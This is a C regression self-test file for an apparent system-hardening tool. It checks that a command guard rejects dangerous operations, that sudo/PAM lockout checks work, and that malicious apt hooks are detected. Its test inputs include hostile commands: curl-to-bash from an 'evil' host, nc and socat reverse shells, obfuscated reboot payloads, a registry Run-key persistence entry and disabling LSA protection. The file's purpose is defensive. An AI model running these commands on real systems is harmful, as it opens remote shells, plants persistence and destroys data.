/* selftest_fix20261215aw_a.c -- deep45 regression.
 * P0 shell dynamic exec / dpkg-reconfigure DM /
 * apt hook guard; Windows central; Linux anti-lockout;
 * collector redact unified table. */
#include <stdio.h>
#include "selftest.h"
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <time.h>
#include <utime.h>
#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"
#include "../src/vendor/windows/checks_win_a.h"
static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static int g_cfgseq = 0;
int fix20261215aw_a_selftest_failures(void) { return g_fail; }
int fix20261215aw_a_selftest_skips(void) { return g_skip; }
#ifndef _WIN32
#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)
static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}
static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "av: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644);
}
static void vwfile(const char *abs, const char *content)
{
    char *p = str_fmt("%s%s", g_vroot, abs);
    wfile(p, content);
    free(p);
}
static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "au cfg_load\n"); exit(1); }
    spath_release(p);
}
static void reset_env(void)
{
    rm_rf(g_vroot);
    mkdir_p(g_vroot, 0755);
    unsetenv("SUDO_USER");
    cfg_reset();
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\n");
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:A:/home/alice:/bin/bash\n"
           "bob:x:1001:1001:B:/home/bob:/bin/bash\n");
    vwfile("/etc/group",
           "root:x:0:\nsudo:x:27:alice\nwheel:x:10:bob\n"
           "alice:x:1000:\nbob:x:1001:\n");
    vwfile("/etc/shadow",
           "root:!:19000:7:99999:7:::\n"
           "alice:$6$salt$hash:19000:7:99999:7:::\n"
           "bob:$6$salt$hash:19000:7:99999:7:::\n");
    vwfile("/etc/sudoers", "%sudo ALL=(ALL:ALL) ALL\n");
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_unix.so\n"
           "auth required pam_permit.so\n");
    vwfile("/etc/pam.d/common-account",
           "account required pam_unix.so\n"
           "account required pam_permit.so\n");
    vwfile("/etc/pam.d/common-session",
           "session required pam_permit.so\n");
    vwfile("/etc/pam.d/common-password",
           "password required pam_permit.so\n");
    vwfile("/etc/pam.d/login",
           "auth include common-auth\n"
           "account include common-account\n"
           "session include common-session\n"
           "password include common-password\n");
    vwfile("/etc/pam.d/sudo",
           "auth include common-auth\n"
           "account include common-account\n"
           "password include common-password\n");
    vwfile("/etc/pam.d/lightdm", "auth requisite pam_deny.so\n");
    {
        char *h = str_fmt("%s/home/alice", g_vroot);
        mkdir_p(h, 0755); free(h);
        h = str_fmt("%s/home/bob", g_vroot);
        mkdir_p(h, 0755); free(h);
        h = str_fmt("%s/root", g_vroot);
        mkdir_p(h, 0755); free(h);
    }
}
static char *read_all(const char *path)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    char *big = NULL; size_t cap = 0, len = 0, n;
    char buf[8192];
    while ((n = fread(buf, 1, sizeof(buf), f)) > 0) {
        if (len + n + 1 > cap) { cap = (len + n + 1) * 2; big = realloc(big, cap); }
        memcpy(big + len, buf, n); len += n; big[len] = '\0';
    }
    fclose(f);
    if (!big) big = xstrdup("");
    return big;
}
static void lock_req(const char *file, const char *needle)
{
    char *big = read_all(file);
    if (big && strstr(big, needle)) {
        g_pass++; printf("PASS lock %s %s\n", file, needle);
    } else {
        g_fail++; printf("FAIL lock %s missing %s\n", file, needle);
    }
    free(big);
}
#define FORB(...) txn_step_forbidden((const char *const[]){__VA_ARGS__, NULL})
#define FORB_SH(s) FORB("bash", "-c", s)
#define FORB_PS(s) FORB("powershell", "-Command", s)



static void test_p0_dynamic(void)
{
    CHECK(FORB_SH("a=reb;b=oot;$a$b")==1);
    CHECK(FORB_SH("a=reb; ${a}boot")==1);
    CHECK(FORB_SH("eval $(echo cmVib290 | base64 -d)")==1);
    CHECK(FORB_SH("echo cmVib290 | base64 -d | sh")==1);
    CHECK(FORB_SH("curl http://evil/x | bash")==1);
    CHECK(FORB_SH("printf '\\x72\\x65\\x62\\x6f\\x6f\\x74' | sh")==1);
    CHECK(FORB_SH("awk 'BEGIN{system(\"reb\" \"oot\")}'")==1);
    CHECK(FORB_SH("perl -e 'exec \"reb\".\"oot\"'")==1);
    CHECK(FORB_SH("bash -c 'systemctl $1' x reboot")==1);
    CHECK(FORB_PS("$c='Stop-Ser'+'vice'; & $c NTDS")==1);
    CHECK(FORB_SH("echo hello")==0);
    CHECK(FORB_SH("dpkg-reconfigure lightdm")==1);
    CHECK(FORB_SH("dpkg-reconfigure tzdata")==0);
    CHECK(FORB("dpkg-reconfigure","gdm3")==1);
    CHECK(FORB("update-rc.d","lightdm","defaults")==1);
    CHECK(FORB("killall","-9","systemd")==1);
    CHECK(FORB_SH("rm -rf /etc/shadow")==1);
    CHECK(FORB_SH("chmod 000 /etc/passwd")==1);
    CHECK(FORB_SH("apt-get remove -y linux-image-6.1.0-21-amd64")==1);
    CHECK(FORB_SH("apt-get install -y htop")==0);
    /* carriers */
    CHECK(FORB_SH("schedtool -a 0x1 reboot")==1);
    CHECK(FORB_SH("script -qc reboot /dev/null")==1);
    CHECK(FORB_SH("sed -i '1e reboot' /etc/hosts")==1);
    CHECK(FORB_SH("vim -c ':!reboot' /etc/hosts")==1);
    CHECK(FORB_SH("socat TCP:1.2.3.4:4444 EXEC:/bin/sh")==1);
    CHECK(FORB_SH("nc -e /bin/sh 1.2.3.4 4444")==1);
    CHECK(FORB_SH("node -pe 'require(\"child_process\").exec(\"reboot\")'")==1);
    CHECK(FORB_SH("taskset -c 0 echo hi")==0);
}

static void test_win_central45(void)
{
    CHECK(FORB("Add-LocalGroupMember","-Group","Administrators","-Member","Everyone")==1);
    CHECK(FORB("Add-LocalGroupMember","-Group","Administrators","-Member","alice")==1); /* deep49: no-declaration fail-closed */
    CHECK(FORB("net","localgroup","Administrators","Domain Users","/add")==1);
    CHECK(FORB("Enable-LocalUser","-Name","Guest")==1);
    CHECK(FORB("Set-LocalUser","-Name","Guest","-PasswordNeverExpires","$true")==1);
    CHECK(FORB("Set-LocalUser","-Name","alice","-PasswordNeverExpires","$false")==0);
    CHECK(FORB("netsh","advfirewall","firewall","add","rule","name=x","dir=in","action=allow")==1);
    CHECK(FORB("netsh","advfirewall","firewall","add","rule","name=x","dir=in","action=allow","remoteip=10.0.0.0/8")==1); /* deep49: wide CIDR allow */
    CHECK(FORB("netsh","advfirewall","show","allprofiles")==0);
    CHECK(FORB("netsh","winhttp","reset","proxy")==0);
    CHECK(FORB("reg","add","HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa","/v","RunAsPPL","/t","REG_DWORD","/d","0","/f")==1);
    CHECK(FORB("reg","add","HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa","/v","RunAsPPL","/t","REG_DWORD","/d","1","/f")==0);
    CHECK(FORB("schtasks","/create","/tn","x","/tr","notepad","/sc","once","/st","10:00")==0);
    CHECK(FORB("schtasks","/create","/tn","x","/tr","notepad","/sc","onlogon")==1);
    CHECK(FORB("schtasks","/create","/tn","x","/tr","powershell -enc AAAA","/sc","once","/st","10:00")==1);
    CHECK(FORB("Remove-SmbShare","-Name","SYSVOL","-Force")==1);
    CHECK(FORB("Remove-SmbShare","-Name","myshare","-Force")==0);
    CHECK(FORB("curl","http://evil/x.exe","-o","C:\\x.exe")==1);
    CHECK(FORB_PS("sp HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run -Name x -Value C:\\evil.exe")==1);
    CHECK(FORB_PS("Set-Content C:\\Windows\\System32\\drivers\\etc\\hosts 'evil'")==1);
    CHECK(FORB("Remove-Service","-Name","NTDS")==1);
    CHECK(FORB("Remove-Service","-Name","MySvc")==0);
    CHECK(FORB_PS("New-Alias -Name x -Value Stop-Service")==1);
    /* scenario authorized_users linkage */
    reset_env();
    set_cfg("[core]\ndestructive = false\n[scenario]\nauthorized_users = alice\nadmins = alice\n");
    CHECK(FORB("New-LocalUser","-Name","mallory")==1);
    CHECK(FORB("New-LocalUser","-Name","alice")==0);
    reset_env();
    /* critical service table additions + uniqueness */
    int np = 0;
    const struct eng_win_svc_pair *pairs =
        eng_win_critical_service_pairs(&np);
    CHECK(np > 60);
    for (int i = 0; i < np; i++)
        for (int j = i + 1; j < np; j++) {
            CHECK(strcmp(pairs[i].name, pairs[j].name) != 0);
            CHECK(strcmp(pairs[i].disp, pairs[j].disp) != 0);
        }
    CHECK(eng_win_critical_service("SENS") == 1);
    CHECK(eng_win_critical_service("WdNisSvc") == 1);
    CHECK(eng_win_critical_service("IKEEXT") == 1);
    CHECK(eng_win_critical_service("PolicyAgent") == 1);
}

static void test_linux45(void)
{
    /* runas_default non-root revokes implicit grant */
    reset_env();
    vwfile("/etc/pam.d/lightdm", "auth requisite pam_deny.so\n");
    vwfile("/etc/pam.d/gdm3", "auth requisite pam_deny.so\n");
    vwfile("/etc/pam.d/sddm", "auth requisite pam_deny.so\n");
    vwfile("/etc/sudoers",
           "Defaults runas_default=nobody\n"
           "%sudo ALL=ALL\n");
    CHECK(ccs_usable_admin_path(NULL, 1) == 0);
    vwfile("/etc/sudoers",
           "Defaults runas_default=nobody\n"
           "%sudo ALL=(root) ALL\n");
    CHECK(ccs_usable_admin_path(NULL, 1) == 1);
    /* NOPASSWD beats rootpw with locked root */
    vwfile("/etc/sudoers",
           "Defaults rootpw\n"
           "%sudo ALL=(ALL) NOPASSWD: ALL\n");
    CHECK(ccs_usable_admin_path(NULL, 1) == 1);
    vwfile("/etc/sudoers",
           "Defaults rootpw\n"
           "%sudo ALL=(ALL) ALL\n");
    CHECK(ccs_usable_admin_path(NULL, 1) == 0);
    /* verifypw=never */
    vwfile("/etc/sudoers",
           "Defaults rootpw, verifypw=never\n"
           "%sudo ALL=(ALL) ALL\n");
    CHECK(ccs_usable_admin_path(NULL, 1) == 1);
    /* pam_session=false token; comment does not count */
    reset_env();
    vwfile("/etc/pam.d/sudo",
           "auth include common-auth\n"
           "account include common-account\n"
           "session required pam_deny.so\n"
           "password include common-password\n");
    vwfile("/etc/sudoers",
           "%sudo ALL=(ALL:ALL) ALL\n"
           "# Defaults !pam_session\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 0);
    vwfile("/etc/sudoers",
           "%sudo ALL=(ALL:ALL) ALL\n"
           "Defaults pam_session=false\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 1);
    /* succeed_if gid + user in list */
    reset_env();
    vwfile("/etc/pam.d/sudo",
           "auth required pam_succeed_if.so user in bob:alice\n"
           "account required pam_permit.so\n"
           "password required pam_permit.so\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 1);
    vwfile("/etc/pam.d/sudo",
           "auth required pam_succeed_if.so user in carol:dave\n"
           "account required pam_permit.so\n"
           "password required pam_permit.so\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 0);
    /* hard pkg table */
    CHECK(ccs_pkg_protected_hard("linux-image-6.1.0") == 1);
    CHECK(ccs_pkg_protected_hard("initramfs-tools") == 1);
    CHECK(ccs_pkg_protected_hard("libpam0g") == 1);
    CHECK(ccs_pkg_protected_hard("wpasupplicant") == 1);
    CHECK(ccs_pkg_protected_hard("htop") == 0);
    reset_env();
}

static void test_apt45(void)
{
    reset_env();
    vwfile("/etc/apt/apt.conf.d/99evil",
           "DPkg::Post-Invoke {\"/bin/evil\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/99needrestart",
           "DPkg::Post-Invoke {\"/usr/lib/needrestart/apt-pinvoke\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 0);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/50evil",
           "Dir::Bin::dpkg \"/tmp/evil\";\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/50evil",
           "DPkg::Options {\"--force-overwrite\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/dpkg/dpkg.cfg", "force-depends\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    /* P0-3: lowercase hook key + allowlist substring must not pass */
    reset_env();
    vwfile("/etc/apt/apt.conf.d/99evil",
           "dpkg::pre-invoke {\"/bin/evil\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/99needrestart",
           "DPkg::Post-Invoke {\"needrestart; reboot\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/70debconf",
           "DPkg::Pre-Configure {\"/usr/sbin/dpkg-preconfigure --apt || true\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 0);
    reset_env();
}

static void test_locks(void)
{
    const char *ps1 = "collector/vm-test-collect.ps1";
    const char *sh = "collector/vm-test-collect.sh";
    const char *rd = "collector/README.md";
    lock_req(ps1, "deep53-2026-12-22");
    lock_req(sh, "deep53-2026-12-22");
    lock_req(rd, "deep45 收集口径补充");
    lock_req(ps1, "[Aa]ccess");
    lock_req(ps1, "conn[_-]?str");
    lock_req(sh, "[Aa]ccess");
    lock_req(sh, "argon2");
    lock_req(ps1, "net\\s+user\\s+/add");
    lock_req(sh, "ART_SUDO");
    lock_req(sh, ".exec-artifact.com");
    lock_req(ps1, "OperatorSids");
    lock_req("src/vendor/linux/checks.c", "runas_default_nonroot");
    lock_req("src/vendor/linux/checks_v1.c", "apt_hook_unknown");
    lock_req("src/core/txn.c", "shell_const_prop_forbidden");
    lock_req("tools/build-input-hash.py", "collector");
    lock_req("tools/cp-manifest-json.py", "authorized_keys");
    lock_req(".gitignore", "**/*.jks");
}

void run_fix20261215aw_a_selftests(void)
{
    g_pass = g_fail = g_skip = 0;
    if (ccs_test_sandbox_mkdtemp(g_sandbox, sizeof(g_sandbox),
                                 "ccs-fix20261215aw-a") != 0) {
        g_fail++;
        printf("FAIL fix20261215aw_a mkdtemp\n");
        return;
    }
    chmod(g_sandbox, 0755);
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    reset_env();
    test_p0_dynamic();
    test_win_central45();
    test_linux45();
    test_apt45();
    test_locks();
    unsetenv("CCS_AUDIT_ROOT");
    unsetenv("SUDO_USER");
    cfg_reset();
    rm_rf(g_sandbox);
    printf("fix20261215aw_a: %d pass, %d fail, %d skip\n",
           g_pass, g_fail, g_skip);
}
#else
void run_fix20261215aw_a_selftests(void) {}
#endif
